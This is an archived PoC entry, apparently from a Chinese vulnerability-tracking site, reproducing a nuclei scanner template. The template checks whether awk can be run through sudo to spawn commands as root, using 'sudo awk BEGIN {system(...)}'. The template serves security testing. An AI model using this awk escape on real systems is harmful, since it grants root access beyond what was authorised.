---
title: 'privesc-awk: awk - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: awk
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-awk.yaml
biupoc_url: https://poc.biu.life/ti/GWiMaOsE4EqaC_yYpAiUmi3s7dqzlY0xhnqb4SGbWHcLJTzwayhOuHcc6xNTu6yNr9Wh6xC-Oys4-y5f
references:
- https://gtfobins.github.io/gtfobins/awk/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/awk.html
- https://www.hacknos.com/awk-privilege-escalation/
- https://research.splunk.com/endpoint/4510cae0-96a2-4840-9919-91d262db210a/
- https://research.splunk.com/endpoint/0dcf43b9-50d8-42a6-acd9-d1c9201fe6ae/
- https://medium.com/@ibm_ptc_security/linux-based-privilege-escalation-techniques-1e9b83269a75
- https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/linux-privilege-escalation.md
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
---

# privesc-awk: awk - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GWiMaOsE4EqaC_yYpAiUmi3s7dqzlY0xhnqb4SGbWHcLJTzwayhOuHcc6xNTu6yNr9Wh6xC-Oys4-y5f) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：awk
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AWK is a domain-specific language designed for text processing and typically used as a data extraction and reporting tool. Like sed and grep, it is a filter, and is a standard feature of most Unix-like operating systems.

## PoC

```yaml
id: privesc-awk

info:
  name: awk - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    AWK is a domain-specific language designed for text processing and typically used as a data extraction and reporting tool. Like sed and grep, it is a filter, and is a standard feature of most Unix-like operating systems.
  reference:
    - https://gtfobins.github.io/gtfobins/awk/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,awk,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
        whoami

  - engine:
      - sh
      - bash
    source: |
        awk 'BEGIN {system("whoami")}'

  - engine:
      - sh
      - bash
    source: |
        sudo awk 'BEGIN {system("whoami")}'

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a00463044022001ad14e199723030dc5f74ade3af9ef2c9aff93b0fbd2689ea4311206cf5e05502205872f5d49abda7895bbeac0c9ba61a7e98ff35ed15dc8a0dbeb7258b750733cc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-awk-awk-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-awk-awk-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-awk.yaml
- https://gtfobins.github.io/gtfobins/awk/
- https://ihsansencan.github.io/privilege-escalation/linux/binaries/awk.html
- https://www.hacknos.com/awk-privilege-escalation/
- https://research.splunk.com/endpoint/4510cae0-96a2-4840-9919-91d262db210a/
- https://research.splunk.com/endpoint/0dcf43b9-50d8-42a6-acd9-d1c9201fe6ae/
- https://medium.com/@ibm_ptc_security/linux-based-privilege-escalation-techniques-1e9b83269a75
- https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/linux-privilege-escalation.md
- https://hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
